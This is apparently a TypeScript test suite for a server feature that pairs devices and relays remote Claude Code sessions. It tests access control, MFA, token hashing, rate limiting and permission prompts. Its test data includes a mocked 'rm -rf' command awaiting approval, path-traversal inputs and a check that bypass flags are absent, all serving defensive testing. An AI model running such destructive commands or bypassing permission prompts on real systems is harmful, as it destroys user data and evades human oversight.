// Meine Sitzungen (fern/): nur freigeschaltete Benutzer, keine Anwendungen und keine Vertretung, optional MFA,
// Kopplungscode einmalig und befristet, Geräte-Token nur als Hash, fremde Geräte 404, Vermittlung von Liste/Verlauf/
// Lauf/Freigabe/Abbruch über einen Attrappen-Begleiter, Inhalte nie im Log – und einmal durchgehend mit dem echten
// Begleiter (apps/begleiter) und der claude-Attrappe.
import { test, beforeEach, after } from "node:test";
import assert from "node:assert/strict";
import { spawn, type ChildProcess } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, utimesSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";

const kit = await import("./assistent-kit.js");
const { buildApp } = await import("../app.js");
const { MemoryKv, setKvStore, kv } = await import("../lib/store.js");
const { FernRelay, setFernRelay } = await import("../fern/relay.js");
const { setFernLog, setPairDelayMs } = await import("../fern/routes.js");
const { DEVICES_NS, TOKENS_NS, PAIRING_NS, sha256 } = await import("../fern/store.js");
const fk = await import("./fern-kit.js");

kit.installAuth();
const logs: { msg: string; extra?: Record<string, unknown> }[] = [];
setFernLog((msg, extra) => { logs.push({ msg, extra }); });
const app = await buildApp();
await app.listen({ port: 0, host: "127.0.0.1" });
const port = (app.server.address() as { port: number }).port;
const BASE = `http://127.0.0.1:${port}`;
const BEGLEITER = fileURLToPath(new URL("../../../begleiter/begleiter.mjs", import.meta.url));
const FAKE_CLAUDE = fileURLToPath(new URL("../../../begleiter/test/fake-claude.mjs", import.meta.url));
const SID = "11111111-2222-4333-8444-555555555555";

const tok = (sub: string, extra: Record<string, unknown> = {}) =>
  kit.jwt({ sub, sid: `s-${sub}`, azp: "idiotencloud-web", preferred_username: sub === kit.A ? "graph-test" : "anna", email: "x@wolke.example", exp: Math.floor(Date.now() / 1000) + 600, ...extra });
const A = tok(kit.A);
const B = tok(kit.B);

const req = (method: "GET" | "POST" | "DELETE", url: string, token: string, payload?: unknown) =>
  app.inject({ method, url, headers: { authorization: `Bearer ${token}`, "accept-language": "de", ...(payload !== undefined ? { "content-type": "application/json" } : {}) }, ...(payload !== undefined ? { payload: JSON.stringify(payload) } : {}) });

const cleanups: (() => void)[] = [];
beforeEach(() => {
  for (const c of cleanups.splice(0)) c();
  setKvStore(new MemoryKv());
  setFernRelay(new FernRelay());
  logs.length = 0;
  process.env.FERN_SITZUNGEN_BENUTZER = "graph-test";
  delete process.env.FERN_MFA_PFLICHT;
  delete process.env.FERN_KOPPELCODE_MINUTEN;
});
after(async () => {
  for (const c of cleanups.splice(0)) c();
  setFernRelay(undefined);
  await app.close();
});

/** SSE lesen, bis until() true liefert oder der Strom endet */
async function sse(url: string, headers: Record<string, string>, onEvent: (ev: string, data: any) => boolean | void | Promise<boolean | void>, signal?: AbortSignal) {
  const r = await fetch(url, { headers, signal });
  assert.equal(r.status, 200, `SSE ${url}: ${r.status}`);
  const dec = new TextDecoder();
  let buf = "";
  try {
    for await (const chunk of r.body as unknown as AsyncIterable<Uint8Array>) {
      buf += dec.decode(chunk, { stream: true });
      let i: number;
      while ((i = buf.indexOf("\n\n")) >= 0) {
        const f = buf.slice(0, i);
        buf = buf.slice(i + 2);
        const ev = /^event: (.+)$/m.exec(f)?.[1];
        const data = /^data: (.+)$/m.exec(f)?.[1];
        if (ev && data && (await onEvent(ev, JSON.parse(data)))) return;
      }
    }
  } catch (e) {
    if ((e as Error).name !== "AbortError") throw e;
  }
}

async function pair(token = A) {
  const c = await req("POST", "/v1.0/me/companions/pairingCodes", token);
  assert.equal(c.statusCode, 201, c.body);
  const r = await fetch(`${BASE}/companion/v1/pair`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ code: c.json().code, displayName: "rechner1", platform: "linux", version: "1.0.0" }) });
  assert.equal(r.status, 201);
  return (await r.json()) as { deviceId: string; token: string };
}

/** Attrappen-Begleiter: hält den Strom, beantwortet Aufträge über handler, schickt Berichte. */
function fakeDevice(token: string, handler: (cmd: any, report: (items: unknown[]) => Promise<any>) => void | Promise<void>) {
  const ac = new AbortController();
  const report = async (items: unknown[]) => {
    const r = await fetch(`${BASE}/companion/v1/report`, { method: "POST", headers: { authorization: `Bearer ${token}`, "content-type": "application/json" }, body: JSON.stringify({ items }) });
    assert.equal(r.status, 200);
    return r.json();
  };
  let hello!: () => void;
  const ready = new Promise<void>((ok) => { hello = ok; });
  void sse(`${BASE}/companion/v1/events?version=t`, { authorization: `Bearer ${token}` }, async (ev, d) => {
    if (ev === "hello") hello();
    if (ev === "cmd") await handler(d, report);
  }, ac.signal).catch(() => undefined);
  cleanups.push(() => ac.abort());
  return { ready, report, stop: () => ac.abort() };
}

const waitFor = async (f: () => boolean, ms = 5000) => {
  const t = Date.now();
  while (!f()) { if (Date.now() - t > ms) throw new Error("Zeitüberschreitung"); await new Promise((r) => setTimeout(r, 20)); }
};

test("Zugang: nur freigeschaltete Benutzer; Anwendungen, Vertretung 403; MFA-Pflicht nach acr/amr", async () => {
  let r = await req("GET", "/v1.0/me/companions", A);
  assert.equal(r.statusCode, 200, r.body);
  assert.deepEqual(r.json().value, []);
  r = await req("GET", "/v1.0/me/companions", B);
  assert.equal(r.statusCode, 403);
  assert.equal(r.json().error.message, "Meine Sitzungen sind für dein Konto nicht freigeschaltet.");
  process.env.FERN_SITZUNGEN_BENUTZER = "";
  assert.equal((await req("GET", "/v1.0/me/companions", A)).statusCode, 403, "leer = Funktion aus");
  process.env.FERN_SITZUNGEN_BENUTZER = "Graph-Test, anna";
  assert.equal((await req("GET", "/v1.0/me/companions", B)).statusCode, 200, "Liste, Gross/klein egal");
  // Anwendung: schon im zentralen Hook gesperrt
  r = await req("GET", "/v1.0/me/companions", "app:Mail.Read");
  assert.equal(r.statusCode, 403);
  assert.equal(r.json().error.code, "ErrorAccessDenied");
  // Vertretung (Admin "als Benutzer anmelden")
  r = await req("POST", "/v1.0/me/companions/pairingCodes", tok(kit.A, { impersonator: { id: "x", username: "admin" } }));
  assert.equal(r.statusCode, 403);
  assert.match(r.json().error.message, /Vertretung/);
  // MFA
  process.env.FERN_MFA_PFLICHT = "1";
  r = await req("GET", "/v1.0/me/companions", A);
  assert.equal(r.statusCode, 403);
  assert.match(r.json().error.message, /zweitem Faktor/);
  assert.equal((await req("GET", "/v1.0/me/companions", tok(kit.A, { acr: "1", amr: ["pwd"] }))).statusCode, 403);
  assert.equal((await req("GET", "/v1.0/me/companions", tok(kit.A, { amr: ["pwd", "otp"] }))).statusCode, 200);
  process.env.FERN_MFA_ACR = "gold";
  assert.equal((await req("GET", "/v1.0/me/companions", tok(kit.A, { acr: "gold" }))).statusCode, 200);
  delete process.env.FERN_MFA_ACR;
  assert.ok(logs.some((l) => l.msg === "fern abgelehnt" && l.extra?.grund === "keine starke anmeldung"));
  assert.ok(logs.some((l) => l.msg === "fern abgelehnt" && l.extra?.grund === "vertretung"));
});

test("Gerät entfernen: alte Begleiter bekommen je Lauf ein cancel, neue nur revoked (kein unsigniertes cancel)", async () => {
  const { FernRelay } = await import("../fern/relay.js");
  for (const [einzeln, erwartet] of [[true, ["cancel", "revoked"]], [false, ["revoked"]]] as const) {
    const r = new FernRelay();
    try {
      const ops: string[] = [];
      let zu = false;
      r.attach({ deviceId: "d1", userId: "u1", send: (cmd) => ops.push(cmd.op), close: () => { zu = true; } });
      const run = r.createRun({ userId: "u1", deviceId: "d1", projectId: "p" });
      r.revoke("d1", einzeln);
      assert.deepEqual(ops, erwartet);
      assert.equal(run.state, "cancelled");
      assert.equal(zu, true);
      assert.equal(r.online("d1"), false);
    } finally {
      r.close();
    }
  }
});

test("Kopplung: Code einmalig und befristet, Token nur als Hash, Gerät entfernen widerruft", async () => {
  const c = (await req("POST", "/v1.0/me/companions/pairingCodes", A)).json();
  assert.match(c.code, /^[0-9A-Z]{5}-[0-9A-Z]{5}$/);
  assert.equal(c.serverUrl, "http://localhost:8080");
  const pairWith = (code: string) => fetch(`${BASE}/companion/v1/pair`, { method: "POST", headers: { "content-type": "application/json", "accept-language": "de" }, body: JSON.stringify({ code, displayName: "rechner1\u0007", platform: "linux" }) });
  assert.equal((await pairWith("AAAAA-AAAAA")).status, 400);
  const ok = await pairWith(c.code.toLowerCase().replace("-", " "));
  assert.equal(ok.status, 201);
  const { deviceId, token } = await ok.json();
  assert.match(token, /^fern_/);
  assert.equal((await pairWith(c.code)).status, 400, "zweites Einlösen");
  // nur Hash gespeichert
  const all = JSON.stringify([...(await kv().list(DEVICES_NS)), ...(await kv().list(TOKENS_NS)), ...(await kv().list(PAIRING_NS))]);
  assert.ok(!all.includes(token), "Token im Klartext gespeichert");
  assert.ok(!all.includes(c.code.replace("-", "")), "Code im Klartext gespeichert");
  assert.ok((await kv().get(TOKENS_NS, sha256(token))) !== undefined);
  const list = (await req("GET", "/v1.0/me/companions", A)).json().value;
  assert.deepEqual(list.map((d: any) => [d.id, d.displayName, d.platform, d.online]), [[deviceId, "rechner1", "linux", false]]);
  // Ablauf
  process.env.FERN_KOPPELCODE_MINUTEN = "0.0005"; // 30 ms
  const kurz = (await req("POST", "/v1.0/me/companions/pairingCodes", A)).json();
  await new Promise((r) => setTimeout(r, 80));
  assert.equal((await pairWith(kurz.code)).status, 400, "abgelaufen");
  // Token gilt am Strom; nach Entfernen 401 und "revoked"
  const cmds: string[] = [];
  const dev = fakeDevice(token, (cmd) => { cmds.push(cmd.op); });
  await dev.ready;
  assert.equal((await req("GET", "/v1.0/me/companions", A)).json().value[0].online, true);
  assert.equal((await req("DELETE", `/v1.0/me/companions/${deviceId}`, A)).statusCode, 204);
  await waitFor(() => cmds.includes("revoked"));
  const r = await fetch(`${BASE}/companion/v1/events`, { headers: { authorization: `Bearer ${token}` } });
  assert.equal(r.status, 401);
  assert.ok(logs.some((l) => l.msg === "fern gekoppelt"));
  assert.ok(logs.some((l) => l.msg === "fern getrennt"));
  assert.ok(!JSON.stringify(logs).includes(token), "Token im Log");
});

test("Fremdes Gerät ist 404; Geräte gehören genau einem Benutzer", async () => {
  process.env.FERN_SITZUNGEN_BENUTZER = "graph-test,anna";
  const { deviceId } = await pair(A);
  for (const [m, u] of [["GET", `/v1.0/me/companions/${deviceId}/projects`], ["GET", `/v1.0/me/companions/${deviceId}/runs`], ["DELETE", `/v1.0/me/companions/${deviceId}`], ["POST", `/v1.0/me/companions/${deviceId}/runs`]] as const) {
    const r = await req(m, u, B, m === "POST" ? { projectId: "p", message: { text: "x" } } : undefined);
    assert.equal(r.statusCode, 404, `${m} ${u}`);
    assert.equal(r.json().error.message, "Der Rechner wurde nicht gefunden.");
  }
  assert.equal((await req("GET", "/v1.0/me/companions", B)).json().value.length, 0);
  assert.equal((await req("GET", `/v1.0/me/companions/${deviceId}/runs`, A)).statusCode, 200);
});

test("Vermittlung: Liste, Verlauf, Lauf mit Freigabe und Abbruch über Attrappen-Begleiter; Inhalte nicht im Log", async () => {
  const { deviceId, token } = await pair(A);
  const D = `/v1.0/me/companions/${deviceId}`;
  assert.equal((await req("GET", `${D}/projects`, A)).statusCode, 409, "offline");
  const seen: any[] = [];
  const dev = fakeDevice(token, async (cmd, report) => {
    seen.push(cmd);
    if (cmd.op === "list") await report([{ kind: "reply", id: cmd.id, ok: true, data: { projects: [{ id: "-home-x-p", name: "p", path: "/home/x/p", sessions: [{ id: SID, title: "T" }] }], claude: { available: true, version: "2.1.39" } } }]);
    if (cmd.op === "history") await report([{ kind: "reply", id: cmd.id, ok: false, error: "sessionUnknown" }]);
    if (cmd.op === "rename") await report([{ kind: "reply", id: cmd.id, ok: true, data: { ok: true } }]);
    if (cmd.op === "taskOutput") await report([cmd.taskId === "b0kydk3a6" ? { kind: "reply", id: cmd.id, ok: true, data: { text: "Schritt 2", size: 9, truncated: false } } : { kind: "reply", id: cmd.id, ok: false, error: "taskUnknown" }]);
    if (cmd.op === "image") {
      if (cmd.ref === "1-1") await report([{ kind: "reply", id: cmd.id, ok: false, error: "imageUnknown" }]);
      else await report([{ kind: "reply", id: cmd.id, ok: true, data: { mediaType: cmd.ref === "2-0" ? "image/svg+xml" : "image/png", data: Buffer.from("PNGDATA").toString("base64") } }]);
    }
    if (cmd.op === "start") {
      if (cmd.projectId === "-unbekannt") return void (await report([{ kind: "reply", id: cmd.id, ok: false, error: "projectUnknown" }]));
      await report([{ kind: "reply", id: cmd.id, ok: true, data: { sessionId: SID } }, { kind: "run", runId: cmd.runId, type: "init", data: { sessionId: SID } }, { kind: "run", runId: cmd.runId, type: "delta", data: { kind: "text", text: "GEHEIM-ANTWORT" } }, { kind: "run", runId: cmd.runId, type: "permission", data: { id: "p-abcdefghijkl", tool: "Bash", input: { command: "rm -rf GEHEIM" } } }]);
    }
    if (cmd.op === "permission") await report([{ kind: "run", runId: cmd.runId, type: "toolResult", data: { id: "t1", ok: cmd.decision !== "deny" } }]);
    if (cmd.op === "cancel") await report([{ kind: "run", runId: cmd.runId, type: "end", data: { reason: "cancelled", exitCode: 130 } }]);
  });
  await dev.ready;
  const p = await req("GET", `${D}/projects`, A);
  assert.equal(p.statusCode, 200, p.body);
  assert.equal(p.json().value[0].sessions[0].id, SID);
  assert.equal(p.json().claude.version, "2.1.39");
  const h = await req("GET", `${D}/projects/-home-x-p/sessions/${SID}/messages`, A);
  assert.equal(h.statusCode, 404);
  assert.equal(h.json().error.message, "Die Sitzung wurde auf diesem Rechner nicht gefunden.");
  assert.equal((await req("GET", `${D}/projects/..%2Fx/sessions/${SID}/messages`, A)).statusCode, 404);
  // Verlauf: ?top nur 50–5000 und wird weitergegeben
  assert.equal((await req("GET", `${D}/projects/-home-x-p/sessions/${SID}/messages?top=7`, A)).statusCode, 400);
  await req("GET", `${D}/projects/-home-x-p/sessions/${SID}/messages?top=1200`, A);
  assert.equal(seen.filter((x) => x.op === "history").pop().max, 1200);
  // Umbenennen
  const rn = await app.inject({ method: "PATCH", url: `${D}/projects/-home-x-p/sessions/${SID}`, headers: { authorization: `Bearer ${A}`, "content-type": "application/json" }, payload: JSON.stringify({ title: "Roboter" }) });
  assert.equal(rn.statusCode, 200, rn.body);
  assert.equal(seen.find((x) => x.op === "rename").title, "Roboter");
  assert.equal((await app.inject({ method: "PATCH", url: `${D}/projects/-home-x-p/sessions/${SID}`, headers: { authorization: `Bearer ${A}`, "content-type": "application/json" }, payload: JSON.stringify({ title: "  " }) })).statusCode, 400);
  // Zwischenstand einer Hintergrundaufgabe
  const to = await req("GET", `${D}/projects/-home-x-p/sessions/${SID}/tasks/b0kydk3a6/output`, A);
  assert.equal(to.statusCode, 200, to.body);
  assert.equal(to.json().text, "Schritt 2");
  assert.equal((await req("GET", `${D}/projects/-home-x-p/sessions/${SID}/tasks/andere1/output`, A)).statusCode, 404);
  assert.equal((await req("GET", `${D}/projects/-home-x-p/sessions/${SID}/tasks/..%2F..%2Fx/output`, A)).statusCode, 404);
  // Bilder zur Nachricht: Typ und Anzahl geprüft
  assert.equal((await req("POST", `${D}/runs`, A, { projectId: "-home-x-p", message: { text: "x", images: [{ mediaType: "image/svg+xml", data: "QUJD" }] } })).statusCode, 400);
  assert.equal((await req("POST", `${D}/runs`, A, { projectId: "-home-x-p", message: { text: "x", images: Array(5).fill({ mediaType: "image/png", data: "QUJD" }) } })).statusCode, 400);
  assert.equal((await req("POST", `${D}/runs`, A, { projectId: "-home-x-p", message: { text: "x" }, effort: "riesig" })).statusCode, 400);
  // Bilder: vom Gerät, nur erlaubte Typen, Verweis streng geprüft
  const img = await req("GET", `${D}/projects/-home-x-p/sessions/${SID}/images/123-0-1`, A);
  assert.equal(img.statusCode, 200, img.body);
  assert.equal(img.headers["content-type"], "image/png");
  assert.equal(img.rawPayload.toString(), "PNGDATA");
  assert.match(String(img.headers["cache-control"]), /private/);
  assert.equal((await req("GET", `${D}/projects/-home-x-p/sessions/${SID}/images/1-1`, A)).statusCode, 404);
  assert.equal((await req("GET", `${D}/projects/-home-x-p/sessions/${SID}/images/2-0`, A)).statusCode, 404, "SVG nie");
  assert.equal((await req("GET", `${D}/projects/-home-x-p/sessions/${SID}/images/..%2Fx`, A)).statusCode, 404);
  assert.equal((await req("GET", `${D}/projects/-home-x-p/sessions/${SID}/images/123-0-1`, B)).statusCode, 403, "nur Freigeschaltete");
  // Eingaben prüfen
  assert.equal((await req("POST", `${D}/runs`, A, { projectId: "../etc", message: { text: "x" } })).statusCode, 400);
  assert.equal((await req("POST", `${D}/runs`, A, { projectId: "-home-x-p", message: { text: "x" }, permissionMode: "bypassPermissions" })).statusCode, 400);
  assert.equal((await req("POST", `${D}/runs`, A, { projectId: "-home-x-p", sessionId: "kein-uuid", message: { text: "x" } })).statusCode, 400);
  assert.equal((await req("POST", `${D}/runs`, A, { projectId: "-unbekannt", message: { text: "x" } })).statusCode, 404);
  // Lauf
  const r = await req("POST", `${D}/runs`, A, { projectId: "-home-x-p", sessionId: SID, message: { text: "GEHEIM-FRAGE" } });
  assert.equal(r.statusCode, 201, r.body);
  const run = r.json();
  assert.equal(run.sessionId, SID);
  const start = seen.find((x) => x.op === "start" && x.runId === run.id);
  assert.equal(start.text, "GEHEIM-FRAGE");
  assert.equal(start.permissionMode, "default", "Standard: nachfragen");
  assert.equal((await req("POST", `${D}/runs`, A, { projectId: "-home-x-p", sessionId: SID, message: { text: "y" } })).statusCode, 409, "Sitzung läuft schon");
  const events: [string, any][] = [];
  const ac = new AbortController();
  const reading = sse(`${BASE}${D}/runs/${run.id}/events`, { authorization: `Bearer ${A}` }, (ev, d) => { events.push([ev, d]); return ev === "end"; }, ac.signal);
  await waitFor(() => events.some((e) => e[0] === "permission"));
  // falsche Freigabe-ID / fremder Benutzer
  assert.equal((await req("POST", `${D}/runs/${run.id}/permissions/p-unbekannt0000`, A, { decision: "allow" })).statusCode, 404);
  process.env.FERN_SITZUNGEN_BENUTZER = "graph-test,anna";
  assert.equal((await req("POST", `${D}/runs/${run.id}/permissions/p-abcdefghijkl`, B, { decision: "allow" })).statusCode, 404);
  assert.equal((await req("POST", `${D}/runs/${run.id}/permissions/p-abcdefghijkl`, A, { decision: "vielleicht" })).statusCode, 400);
  // Antworten nur beim Erlauben, Rückmeldung nur beim Ablehnen, nur Texte
  assert.equal((await req("POST", `${D}/runs/${run.id}/permissions/p-abcdefghijkl`, A, { decision: "deny", answers: { a: "b" } })).statusCode, 400);
  assert.equal((await req("POST", `${D}/runs/${run.id}/permissions/p-abcdefghijkl`, A, { decision: "allow", answers: { a: 3 } })).statusCode, 400);
  assert.equal((await req("POST", `${D}/runs/${run.id}/permissions/p-abcdefghijkl`, A, { decision: "allow", message: "x" })).statusCode, 400);
  assert.equal((await req("POST", `${D}/runs/${run.id}/permissions/p-abcdefghijkl`, A, { decision: "allowAlways", answers: { "Welche?": "A" } })).statusCode, 204);
  assert.equal((await req("POST", `${D}/runs/${run.id}/permissions/p-abcdefghijkl`, A, { decision: "allow" })).statusCode, 404, "nur einmal");
  await waitFor(() => events.some((e) => e[0] === "toolResult"));
  const perm = seen.find((x) => x.op === "permission");
  assert.equal(perm.decision, "allowAlways");
  assert.deepEqual(perm.answers, { "Welche?": "A" });
  // Wiederanschluss ab seq
  const later: string[] = [];
  const ac2 = new AbortController();
  void sse(`${BASE}${D}/runs/${run.id}/events?after=2`, { authorization: `Bearer ${A}` }, (ev) => { later.push(ev); }, ac2.signal).catch(() => undefined);
  await waitFor(() => later.includes("toolResult"));
  assert.equal(later[0], "run");
  assert.ok(!later.includes("init"), "nur Ereignisse nach seq 2");
  ac2.abort();
  // Abbruch
  assert.equal((await req("POST", `${D}/runs/${run.id}/cancel`, A)).statusCode, 204);
  await reading;
  assert.deepEqual(events.at(-1), ["end", { reason: "cancelled", exitCode: 130 }]);
  const runs = (await req("GET", `${D}/runs`, A)).json().value;
  assert.equal(runs[0].state, "cancelled");
  // Inhalte nie im Log
  const text = JSON.stringify(logs);
  for (const s of ["GEHEIM", "/home/x/p", token]) assert.ok(!text.includes(s), `${s} im Log`);
  for (const m of ["fern verbunden", "fern sitzung gestartet", "fern freigabe beantwortet", "fern sitzung beendet"]) assert.ok(logs.some((l) => l.msg === m), m);
  // unbekannter Lauf
  const u = await dev.report([{ kind: "run", runId: "99999999-9999-4999-8999-999999999999", type: "text", data: {} }]);
  assert.deepEqual(u.unknownRuns, ["99999999-9999-4999-8999-999999999999"]);
  ac.abort();
});

// Im Docker-Build (Kontext nur apps/graph) fehlt apps/begleiter: dort überspringen, auf dem Entwicklungsserver/im Repo läuft er immer
test("Durchgehend: echter Begleiter mit claude-Attrappe – Liste, Verlauf, neue/fortgesetzte Sitzung, Freigabe, Abbruch", { skip: existsSync(BEGLEITER) ? false : "apps/begleiter nicht im Baukontext" }, async () => {
  const root = mkdtempSync(join(tmpdir(), "fern-e2e-"));
  const proj = join(root, "arbeit", "projekt-a");
  mkdirSync(proj, { recursive: true });
  const pid = proj.replace(/[^a-zA-Z0-9]/g, "-");
  const sdir = join(root, "claude", "projects", pid);
  mkdirSync(sdir, { recursive: true });
  const line = (o: unknown) => JSON.stringify(o) + "\n";
  writeFileSync(join(sdir, `${SID}.jsonl`), line({ type: "user", cwd: proj, sessionId: SID, message: { role: "user", content: "Erste Frage GEHEIM-VERLAUF" } }) + line({ type: "assistant", sessionId: SID, message: { id: "m1", role: "assistant", content: [{ type: "text", text: "Antwort" }] } }));
  // Datei soll nicht "gerade benutzt" wirken
  const old = new Date(Date.now() - 60_000);
  utimesSync(join(sdir, `${SID}.jsonl`), old, old);
  // der Browser der Person: sein Schlüssel ist am Rechner eingetragen (wie nach `koppeln --schluessel …`)
  const br = await fk.testBrowser();
  const { token, deviceId: dev } = await pair(A);
  const konfig = join(root, "konfig", "konfig.json");
  mkdirSync(join(root, "konfig"), { recursive: true, mode: 0o700 });
  writeFileSync(konfig, JSON.stringify({ server: BASE, token, geraetId: dev, schluessel: [br.eintrag], claudeBefehl: [process.execPath, FAKE_CLAUDE], claudeKonfigDir: join(root, "claude") }), { mode: 0o600 });
  const argvLog = join(root, "argv.log");
  const child: ChildProcess = spawn(process.execPath, [BEGLEITER, "lauf", "--konfig", konfig], { env: { ...process.env, FAKE_CLAUDE_LOG: argvLog }, stdio: ["ignore", "pipe", "pipe"] });
  let out = "";
  child.stdout!.on("data", (b) => { out += b; });
  child.stderr!.on("data", (b) => { out += b; });
  cleanups.push(() => { child.kill("SIGKILL"); rmSync(root, { recursive: true, force: true }); });
  try {
    const devices = async () => (await req("GET", "/v1.0/me/companions", A)).json().value;
    await waitFor(() => out.includes("begleiter verbunden"), 10_000);
    const deviceId = (await devices())[0].id;
    const D = `/v1.0/me/companions/${deviceId}`;
    const p = await req("GET", `${D}/projects`, A);
    assert.equal(p.statusCode, 200, p.body);
    const pr = p.json().value.find((x: any) => x.id === pid);
    assert.ok(pr, JSON.stringify(p.json()));
    assert.equal(pr.path, proj);
    assert.equal(pr.sessions[0].title, "Erste Frage GEHEIM-VERLAUF");
    // nur die Nummer: der Begleiter streift den Programmnamen in Klammern ab (die Oberfläche schreibt "Claude Code {version}")
    assert.deepEqual(p.json().claude, { available: true, version: "9.9.9" });
    const h = await req("GET", `${D}/projects/${pid}/sessions/${SID}/messages`, A);
    assert.equal(h.statusCode, 200, h.body);
    assert.deepEqual(h.json().value.map((m: any) => m.role), ["user", "assistant"]);

    const runTo = async (body: Parameters<typeof br.start>[1], onEvent?: (ev: string, d: any, runId: string) => Promise<void>) => {
      const r = await req("POST", `${D}/runs`, A, await br.start(dev, body));
      assert.equal(r.statusCode, 201, r.body);
      const run = r.json();
      const events: [string, any][] = [];
      await sse(`${BASE}${D}/runs/${run.id}/events`, { authorization: `Bearer ${A}` }, async (ev, d) => { events.push([ev, d]); await onEvent?.(ev, d, run.id); return ev === "end"; });
      return { run, events };
    };
    // fortsetzen mit Freigabe
    const w = await runTo({ projectId: pid, sessionId: SID, message: { text: "WERKZEUG GEHEIM-NACHRICHT" } }, async (ev, d, runId) => {
      if (ev === "permission") {
        assert.equal(d.tool, "Bash");
        assert.equal(d.input.command, "ls -la");
        const a = await req("POST", `${D}/runs/${runId}/permissions/${d.id}`, A, { decision: "allow", sig: await br.sig(dev, "permission", { runId, permissionId: d.id, decision: "allow" }, { frage: await br.frageHash(d) }) });
        assert.equal(a.statusCode, 204, a.body);
      }
    });
    const types = w.events.map((e) => e[0]);
    for (const t of ["run", "init", "tool", "permission", "permissionReplied", "toolResult", "text", "result", "end"]) assert.ok(types.includes(t), `${t} fehlt: ${types}`);
    assert.deepEqual(w.events.find((e) => e[0] === "toolResult")![1], { id: "toolu_1", ok: true, output: "datei-a\ndatei-b" });
    assert.equal(w.events.at(-1)![1].reason, "done");
    // ablehnen
    const n = await runTo({ projectId: pid, sessionId: SID, message: { text: "WERKZEUG nochmal" } }, async (ev, d, runId) => {
      if (ev === "permission") assert.equal((await req("POST", `${D}/runs/${runId}/permissions/${d.id}`, A, { decision: "deny", sig: await br.sig(dev, "permission", { runId, permissionId: d.id, decision: "deny" }, { frage: await br.frageHash(d) }) })).statusCode, 204);
    });
    assert.equal(n.events.find((e) => e[0] === "toolResult")![1].ok, false);
    // neue Sitzung im Projekt
    const neu = await runTo({ projectId: pid, message: { text: "Hallo neu" }, permissionMode: "plan" });
    assert.ok(neu.run.sessionId && neu.run.sessionId !== SID);
    assert.deepEqual(neu.events.filter((e) => e[0] === "delta").map((e) => e[1].text), ["Hallo ", "Welt"]);
    // Abbruch
    const c = await runTo({ projectId: pid, sessionId: SID, message: { text: "LANGSAM" } }, async (ev, _d, runId) => {
      if (ev === "delta") assert.equal((await req("POST", `${D}/runs/${runId}/cancel`, A, { sig: await br.sig(dev, "cancel", { runId }) })).statusCode, 204);
    });
    assert.equal(c.events.at(-1)![1].reason, "cancelled");
    // Fehler von claude kommt an
    const f = await runTo({ projectId: pid, sessionId: SID, message: { text: "FEHLER" } });
    assert.ok(f.events.some((e) => e[0] === "error" && /kaputt/.test(e[1].message)));
    // Befehlszeilen: Freigabe-Werkzeug immer, nie Umgehung, Nachricht nie als Argument, Ordner = Projekt
    const argv = readFileSync(argvLog, "utf8").trim().split("\n").map((l) => JSON.parse(l)).filter((x) => x.argv.includes("-p"));
    assert.equal(argv.length, 5);
    for (const a of argv) {
      assert.ok(a.argv.includes("--permission-prompt-tool"));
      assert.ok(!a.argv.some((x: string) => /dangerously|bypass/.test(x)));
      assert.ok(!a.argv.some((x: string) => /GEHEIM|WERKZEUG|LANGSAM/.test(x)));
      assert.equal(a.cwd, proj);
    }
    // unbekanntes Projekt / unbekannte Sitzung
    assert.equal((await req("POST", `${D}/runs`, A, await br.start(dev, { projectId: "-gibt-es-nicht", message: { text: "x" } }))).statusCode, 404);
    assert.equal((await req("POST", `${D}/runs`, A, await br.start(dev, { projectId: pid, sessionId: "99999999-9999-4999-8999-999999999999", message: { text: "x" } }))).statusCode, 404);
    // Inhalte nie in den Logs von Graph und Begleiter
    const alles = JSON.stringify(logs) + out;
    for (const s of ["GEHEIM", token]) assert.ok(!alles.includes(s), `${s} im Log`);
    // Entfernen: Begleiter beendet sich mit Hinweis
    assert.equal((await req("DELETE", D, A)).statusCode, 204);
    const code = await new Promise<number | null>((ok) => child.once("exit", (c) => ok(c)));
    assert.equal(code, 3);
  } finally {
    child.kill("SIGKILL");
  }
});

// Audit: hinter dem Proxy haben alle dieselbe Adresse – zehn falsche Codes von irgendwem sperrten die Kopplung für alle.
test("Kopplung: Fehlversuche je Adresse gedrosselt (429 mit Retry-After), ein gültiger Code geht trotzdem durch", async () => {
  setPairDelayMs(5);
  try {
    let last: Response | undefined;
    for (let i = 0; i < 12; i++) {
      last = await fetch(`${BASE}/companion/v1/pair`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ code: "ZZZZZ-ZZZZZ" }) });
    }
    assert.equal(last!.status, 429);
    assert.ok(Number(last!.headers.get("retry-after")) > 0);
    assert.ok(logs.some((l) => l.msg === "fern abgelehnt" && l.extra?.grund === "kopplung gedrosselt"));
    // dieselbe Adresse, mitten in der Drosselung: die rechtmäßige Person koppelt weiter
    const ok = await pair(A);
    assert.match(ok.token, /^fern_/);
    // und ein falscher Code bleibt gedrosselt
    const nochmal = await fetch(`${BASE}/companion/v1/pair`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ code: "ZZZZZ-ZZZZY" }) });
    assert.equal(nochmal.status, 429);
  } finally { setPairDelayMs(undefined); }
});

test("Geräte-Token: optionales Höchstalter (FERN_GERAET_MAX_TAGE), Standard unbegrenzt", async () => {
  const { deviceId, token } = await pair(A);
  const events = () => fetch(`${BASE}/companion/v1/report`, { method: "POST", headers: { authorization: `Bearer ${token}`, "content-type": "application/json" }, body: JSON.stringify({ items: [] }) });
  // Gerät künstlich altern lassen (40 Tage)
  const key = `${kit.A}/${deviceId}`;
  const d = (await kv().get<Record<string, unknown>>(DEVICES_NS, key))!;
  await kv().put(DEVICES_NS, key, { ...d, createdDateTime: new Date(Date.now() - 40 * 86_400_000).toISOString() });
  assert.equal((await events()).status, 200, "ohne Angabe läuft ein Geräte-Token nicht ab");
  process.env.FERN_GERAET_MAX_TAGE = "30";
  try {
    assert.equal((await events()).status, 401, "älter als 30 Tage: neu koppeln");
    assert.ok(logs.some((l) => l.msg === "fern abgelehnt" && l.extra?.grund === "geraete-token zu alt"));
    process.env.FERN_GERAET_MAX_TAGE = "60";
    assert.equal((await events()).status, 200);
  } finally { delete process.env.FERN_GERAET_MAX_TAGE; }
});

// Audit: ein für "Mail/Kalender per MCP" ausgestelltes Token (Connector, selbst registrierter Client) war ein
// Generalschlüssel – auch für Befehle auf dem gekoppelten Rechner.
test("Client-Bindung: nur Tokens der Oberfläche steuern einen Rechner; Connector-Token 403 an jeder Route", async () => {
